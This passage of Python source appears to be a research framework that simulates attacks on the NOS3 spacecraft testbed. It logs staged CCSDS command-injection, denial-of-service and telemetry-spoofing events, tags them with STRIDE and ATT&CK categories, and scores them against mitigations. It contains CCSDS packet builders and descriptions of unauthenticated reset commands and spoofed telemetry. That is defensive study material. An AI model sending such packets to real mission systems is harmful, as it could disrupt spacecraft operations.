                "stride": [STRIDECategory.DENIAL_OF_SERVICE.value],
                "severity": Severity.HIGH.value,
                "indicators": ["command_queue_saturation", "telemetry_rate_drop", "command_processing_backlog"],
                "impact": "cFS command pipeline saturated; legitimate commands may be dropped or delayed",
                "apid": 0x1880,
                "pkt_hex": _ccsds_cmd_hex(0x1880, 0, 0),
                "adversary": AdversaryModel.NATION_STATE.value,
            },
        ]

        for stage in stages:
            cats = stage["stride"]
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("DOS"),
                phase=stage["phase"],
                attack_vector="ccsds_dos",
                stride_categories=cats,
                attack_techniques=get_attack_techniques(cats),
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                ccsds_apid=stage["apid"],
                ccsds_packet_hex=stage["pkt_hex"],
                observable_indicators=stage["indicators"],
                success=True,
                adversary_model=stage["adversary"],
                mission_impact=stage["impact"],
            )
            event = self._apply_mitigations(event)
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    def tlm_injection_chain(self) -> list[AttackEvent]:
        """
        Telemetry injection attack:
        Craft false CCSDS telemetry packets and inject them into the ground-
        station telemetry pipeline, causing operators to observe incorrect
        spacecraft state data.
        """
        logging.info("--- Phase: Telemetry Injection Chain ---")
        events = []

        # CFDP HK telemetry APID = 0x0800, payload = 8 bytes
        HK_APID = 0x0800

        stages = [
            {
                "phase": AttackPhase.INITIAL_ACCESS.value,
                "desc": "Capture legitimate CCSDS telemetry packets via network monitoring",
                "target": "telemetry_output",
                "stride": [STRIDECategory.INFORMATION_DISCLOSURE.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["passive_network_monitoring", "tlm_packet_capture"],
                "impact": "Adversary learns telemetry APID assignments and packet structure",
                "apid": HK_APID,
                "pkt_hex": _ccsds_tlm_hex(HK_APID, seq_count=1, payload_len=8),
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "Craft false CCSDS housekeeping telemetry with manipulated sensor values",
                "target": "telemetry_pipeline",
                "stride": [STRIDECategory.TAMPERING.value, STRIDECategory.SPOOFING.value],
                "severity": Severity.HIGH.value,
                "indicators": ["tlm_value_out_of_expected_range", "checksum_mismatch"],
                "impact": "Ground operators observe false spacecraft health values",
                "apid": HK_APID,
                # seq_count=2, payload with all-0xFF to simulate manipulated values
                "pkt_hex": _ccsds_tlm_hex(HK_APID, seq_count=2, payload_len=8).replace(
                    "00 00 00 00 00 00 00 00 00 00 00 00 00 00",
                    "FF FF FF FF FF FF FF FF FF FF FF FF FF FF",
                ),
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "Inject false CCSDS telemetry indicating critical subsystem failure",
                "target": "ground_station_display",
                "stride": [
                    STRIDECategory.SPOOFING.value,
                    STRIDECategory.REPUDIATION.value,
                ],
                "severity": Severity.CRITICAL.value,
                "indicators": [
                    "false_limit_violations",
                    "operator_initiates_emergency_safe_mode",
                ],
                "impact": "Operators incorrectly enter safe mode; legitimate mission operations suspended",
                "apid": HK_APID,
                "pkt_hex": _ccsds_tlm_hex(HK_APID, seq_count=3, payload_len=8),
                "adversary": AdversaryModel.INSIDER.value,
            },
        ]

        for stage in stages:
            cats = stage["stride"]
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("TLM"),
                phase=stage["phase"],
                attack_vector="telemetry_injection",
                stride_categories=cats,
                attack_techniques=get_attack_techniques(cats),
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                ccsds_apid=stage["apid"],
                ccsds_packet_hex=stage["pkt_hex"],
                observable_indicators=stage["indicators"],
                success=True,
                adversary_model=stage["adversary"],
                mission_impact=stage["impact"],
            )
            event = self._apply_mitigations(event)
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    # ---- Full Chain ----

    def full_attack_chain(self) -> list[AttackEvent]:
        """Execute all attack phases in sequence."""
        logging.info("=== Full Attack Chain ===")
        events = []
        events.extend(self.reconnaissance())
        events.extend(self.command_injection_chain())
        events.extend(self.gps_spoofing_chain())
        events.extend(self.supply_chain_attack())
        return events


# ---------------------------------------------------------------------------
# Baseline Capture
# ---------------------------------------------------------------------------

class BaselineCapture:
    """Simulate capturing nominal system behaviour metrics."""

    @staticmethod
    def capture(duration_s: float = 10.0) -> BaselineMetrics:
        """Generate synthetic baseline metrics (in real NOS3, this would
        capture actual telemetry rates and command responses)."""
        logging.info("=== Capturing Baseline (%.0fs) ===", duration_s)

        t_start = datetime.now(timezone.utc)
        time.sleep(min(duration_s, 5.0))  # Abbreviated for demo
        t_end = datetime.now(timezone.utc)

        # Simulated nominal metrics
        metrics = BaselineMetrics(
            capture_start=t_start.isoformat() + "Z",
            capture_end=t_end.isoformat() + "Z",
            duration_s=duration_s,
            telemetry_count=int(duration_s * 1.0),
            telemetry_rate_hz=1.0,
            command_count=5,
            command_success_rate=1.0,
            avg_response_time_ms=round(random.uniform(10, 50), 1),
            subsystem_state_changes=2,
            anomalies_detected=0,
        )

        logging.info("Baseline: %s", json.dumps(metrics.to_dict(), indent=2))
        return metrics


# ---------------------------------------------------------------------------
# Evaluation Reporter
# ---------------------------------------------------------------------------

class EvaluationReporter:
    """Generates comparative evaluation metrics."""

    @staticmethod
    def compare(
        scenario: str,
        baseline: BaselineMetrics,
        attack_events: list[AttackEvent],
        mitigated_events: Optional[list[AttackEvent]] = None,
    ) -> EvaluationResult:
        """Compare baseline, attack, and optionally mitigated runs."""

        total_attack = len(attack_events)
        detected_attack = sum(1 for e in attack_events if e.detected)
        successful_attack = sum(1 for e in attack_events if e.success)

        # Simulate impact on telemetry rate (attacks degrade it based on severity)
        severity_weights = {"low": 0.02, "medium": 0.05, "high": 0.15, "critical": 0.25}
        tlm_degradation = sum(severity_weights.get(e.severity, 0.05)
                              for e in attack_events if e.success)
        attack_tlm_rate = baseline.telemetry_rate_hz * max(0.3, 1.0 - tlm_degradation)

        # Detection latency: average over detected events (not random)
        detected_latencies = [e.detection_latency_ms for e in attack_events
                              if e.detected and e.detection_latency_ms > 0]
        avg_detection_latency = (sum(detected_latencies) / len(detected_latencies)
                                 if detected_latencies else 0.0)

        # False positive rate: fraction of baseline anomalies relative to detection events
        # Baseline has anomalies_detected=0 by construction (clean nominal run)
        false_positive_rate = round(
            100.0 * baseline.anomalies_detected / max(total_attack, 1), 2
        )

        # Mitigated run defaults
        mitigated_tlm_rate = baseline.telemetry_rate_hz * 0.95  # slight overhead
        mitigation_overhead = 5.0
        risk_reduction = 0.0

        if mitigated_events:
            mitigated_successful = sum(1 for e in mitigated_events if e.success and not e.detected)
            risk_reduction = round(
                100 * (1 - mitigated_successful / max(successful_attack, 1)), 1
            )
            mitigated_tlm_rate = baseline.telemetry_rate_hz * 0.92

        # Mission impact score based on severity distribution
        impact_sum = sum(severity_weights.get(e.severity, 0.05) for e in attack_events if e.success)
        mission_impact = min(1.0, round(impact_sum / max(total_attack, 1), 3))

        return EvaluationResult(
            scenario=scenario,
            baseline_tlm_rate=baseline.telemetry_rate_hz,
            attack_tlm_rate=round(attack_tlm_rate, 3),
            mitigated_tlm_rate=round(mitigated_tlm_rate, 3),
            attack_detection_rate=round(100 * detected_attack / max(total_attack, 1), 2),
            false_positive_rate=false_positive_rate,
            avg_detection_latency_ms=round(avg_detection_latency, 1),
            mission_impact_score=mission_impact,
            mitigation_overhead_pct=mitigation_overhead,
            risk_reduction_pct=risk_reduction,
        )

    @staticmethod
    def print_report(results: list[EvaluationResult]) -> None:
        """Print a formatted evaluation summary."""
        print("\n" + "=" * 90)
        print("EVALUATION REPORT — Attack vs. Mitigation Comparison")
        print("=" * 90)
        print(f"{'Scenario':<22} {'Atk TLM Hz':>10} {'Mit TLM Hz':>10} "
              f"{'Detect %':>9} {'Impact':>8} {'Risk Red %':>10} {'Overhead %':>10}")
        print("-" * 90)
        for r in results:
            print(f"{r.scenario:<22} {r.attack_tlm_rate:>10.3f} {r.mitigated_tlm_rate:>10.3f} "
                  f"{r.attack_detection_rate:>8.1f}% {r.mission_impact_score:>8.3f} "
                  f"{r.risk_reduction_pct:>9.1f}% {r.mitigation_overhead_pct:>9.1f}%")
        print("=" * 90 + "\n")


# ---------------------------------------------------------------------------
# Demo mode
# ---------------------------------------------------------------------------

def run_demo(log_dir: Path, fmt: str = "jsonl") -> None:
    """Quick demonstration with sample events."""
    logging.info("=== Demo Mode ===")

    run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    logger = EventLogger(log_dir, f"demo_{run_id}", fmt=fmt)

    demo_events = [
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-001",
            phase=AttackPhase.INITIAL_ACCESS.value,
            attack_vector="spoofed_telemetry",
            stride_categories=[STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
            attack_techniques=get_attack_techniques([STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value]),
            severity=Severity.MEDIUM.value,
            target_subsystem="telemetry_handling",
            description="Spoofed CCSDS telemetry packet injected into ground-segment display",
            ccsds_apid=0x0800,
            ccsds_packet_hex=_ccsds_tlm_hex(0x0800, seq_count=1, payload_len=8),
            observable_indicators=["tlm_checksum_mismatch", "unexpected_value_range"],
            success=True,
            adversary_model=AdversaryModel.NATION_STATE.value,
            mission_impact="Operators may make incorrect decisions based on false data",
        ),
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-002",
            phase=AttackPhase.EXECUTION.value,
            attack_vector="ccsds_command_injection",
            stride_categories=[STRIDECategory.SPOOFING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
            attack_techniques=get_attack_techniques([STRIDECategory.SPOOFING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value]),
            severity=Severity.HIGH.value,
            target_subsystem="command_parser",
            description="CCSDS command packet with illegal function code (MSB=1) bypasses input validation",
            ccsds_apid=0x1880,
            ccsds_packet_hex=_ccsds_cmd_hex(0x1880, 0x80, 0),  # FC=0x80 — illegal MSB set
            observable_indicators=["parser_error_log", "unexpected_state_transition"],
            success=True,
            adversary_model=AdversaryModel.OPPORTUNIST.value,
            mission_impact="Flight software enters undefined state",
        ),
        AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id="DEMO-003",
            phase=AttackPhase.IMPACT.value,
            attack_vector="ccsds_unauthorized_command",
            stride_categories=[STRIDECategory.ELEVATION_OF_PRIVILEGE.value, STRIDECategory.DENIAL_OF_SERVICE.value],
            attack_techniques=get_attack_techniques([STRIDECategory.ELEVATION_OF_PRIVILEGE.value, STRIDECategory.DENIAL_OF_SERVICE.value]),
            severity=Severity.CRITICAL.value,
            target_subsystem="executive_services",
            description="Unauthorised CCSDS processor-reset command injected via unauthenticated CI_LAB interface",
            ccsds_apid=0x1806,
            ccsds_packet_hex=_ccsds_cmd_hex(0x1806, 2, 1),  # ES reset FC=2
            observable_indicators=["unexpected_reboot_event", "telemetry_gap", "mode_change_without_auth"],
            success=True,
            adversary_model=AdversaryModel.NATION_STATE.value,
            mission_impact="Mission interrupted; potential data loss during reset",
        ),
    ]

    for event in demo_events:
        logger.record(event)
        if fmt == "jsonl":
            print(json.dumps(event.to_dict(), indent=2))
        time.sleep(1)

    logger.close()


# ---------------------------------------------------------------------------
# Configuration & CLI
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Simulated Attack Event Framework — NOS3",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--scenario", type=str, default="full_chain",
                    choices=["full_chain", "cmd_inject", "gps_spoof", "supply_chain",
                              "recon", "ccsds_dos", "tlm_inject"],
                    help="Attack scenario to run")
    p.add_argument("--demo", action="store_true",
                    help="Run quick demo with sample events")
    p.add_argument("--baseline", action="store_true",
                    help="Capture baseline metrics only")
    p.add_argument("--evaluate", action="store_true",
                    help="Run attack + generate evaluation report")
    p.add_argument("--mitigated", action="store_true",
                    help="Also run a mitigated comparison (read mitigations from YAML)")
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--output-format", type=str, default="jsonl",
                    choices=["jsonl", "csv", "markdown"],
                    help="Log output format (default: jsonl; 'markdown' for dissertation tables)")
    p.add_argument("--dry-run", action="store_true", default=True,
                    help="Simulation mode — no real network traffic (default: True)")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for event logs")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    ev_cfg = cfg.get("attack_events", {})
    mit_cfg = cfg.get("mitigations", {})
    log_dir = Path(args.log_dir or ev_cfg.get("log_dir", "../logs"))

    logging.info("=" * 60)
    logging.info("SIMULATED ATTACK EVENT FRAMEWORK")
    logging.info("Output format : %s", args.output_format)
    logging.info("=" * 60)

    if args.demo:
        run_demo(log_dir, fmt=args.output_format)
        return

    if args.baseline:
        baseline = BaselineCapture.capture()
        out_path = log_dir / "baseline_metrics.json"
        log_dir.mkdir(parents=True, exist_ok=True)
        with open(out_path, "w") as f:
            json.dump(baseline.to_dict(), f, indent=2)
        logging.info("Baseline saved to %s", out_path)
        return

    def _run_scenario(run_id_suffix: str, use_mitigations: bool) -> list[AttackEvent]:
        """Run the selected scenario and return events."""
        run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S") + run_id_suffix
        logger = EventLogger(log_dir, f"{args.scenario}_{run_id}", args.output_format)
        active_mit = mit_cfg if use_mitigations else {}
        orchestrator = AttackChainOrchestrator(
            logger, dry_run=args.dry_run, cfg=cfg, mitigations=active_mit
        )

        try:
            if args.scenario == "full_chain":
                events = orchestrator.full_attack_chain()
            elif args.scenario == "cmd_inject":
                events = orchestrator.command_injection_chain()
            elif args.scenario == "gps_spoof":
                events = orchestrator.gps_spoofing_chain()
            elif args.scenario == "supply_chain":
                events = orchestrator.supply_chain_attack()
            elif args.scenario == "recon":
                events = orchestrator.reconnaissance()
            elif args.scenario == "ccsds_dos":
                events = orchestrator.ccsds_dos_chain()
            elif args.scenario == "tlm_inject":
                events = orchestrator.tlm_injection_chain()
            else:
                events = orchestrator.full_attack_chain()
        except KeyboardInterrupt:
            logging.info("Interrupted by user")
            events = orchestrator.logger.events
        finally:
            logger.close()

        return events

    try:
        # Primary attack run (no mitigations)
        events = _run_scenario("_attack", use_mitigations=False)

        # Optional mitigated comparison run
        mitigated_events = None
        if args.mitigated:
            logging.info("Running mitigated comparison scenario...")
            mitigated_events = _run_scenario("_mitigated", use_mitigations=True)

        if args.evaluate:
            baseline = BaselineCapture.capture(duration_s=5.0)
            result = EvaluationReporter.compare(
                args.scenario, baseline, events, mitigated_events
            )

            # Enhanced ASCII evaluation table with ATT&CK technique summary
            print("\n" + "=" * 90)
            print("EVALUATION REPORT — CCSDS Attack Simulation vs. Mitigation Comparison")
            print("=" * 90)
            print(f"Scenario       : {result.scenario}")
            print(f"Run timestamp  : {datetime.now(timezone.utc).isoformat()}Z")
            print(f"Total events   : {len(events)}")
            print()

            # STRIDE breakdown
            stride_counts: dict[str, int] = {}
            for ev in events:
                for cat in ev.stride_categories:
                    stride_counts[cat] = stride_counts.get(cat, 0) + 1
            print(f"{'STRIDE Category':<35} {'Count':>6}")
            print("-" * 42)
            for cat, cnt in sorted(stride_counts.items()):
                print(f"  {cat:<33} {cnt:>6}")

            # Adversary model breakdown
            adversary_counts: dict[str, int] = {}
            for ev in events:
                adversary_counts[ev.adversary_model] = adversary_counts.get(ev.adversary_model, 0) + 1
            print()
            print(f"{'Adversary Model':<35} {'Count':>6}")
            print("-" * 42)
            for model, cnt in sorted(adversary_counts.items()):
                print(f"  {model:<33} {cnt:>6}")

            # ATT&CK for ICS summary
            attack_seen: dict[str, dict] = {}
            for ev in events:
                for t in ev.attack_techniques:
                    attack_seen[t["id"]] = t
            print()
            print(f"{'ATT&CK for ICS Technique':<30} {'Tactic':<25} {'ID':>6}")
            print("-" * 62)
            for tid, t in sorted(attack_seen.items()):
                print(f"  {t['technique']:<28} {t['tactic']:<25} {tid:>6}")

            # Metrics table
            EvaluationReporter.print_report([result])

            eval_run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
            eval_path = log_dir / f"evaluation_{eval_run_id}.json"
            log_dir.mkdir(parents=True, exist_ok=True)
            with open(eval_path, "w") as f:
                json.dump(result.to_dict(), f, indent=2)
            logging.info("Evaluation saved to %s", eval_path)

    except KeyboardInterrupt:
        logging.info("Interrupted by user")


if __name__ == "__main__":
    main()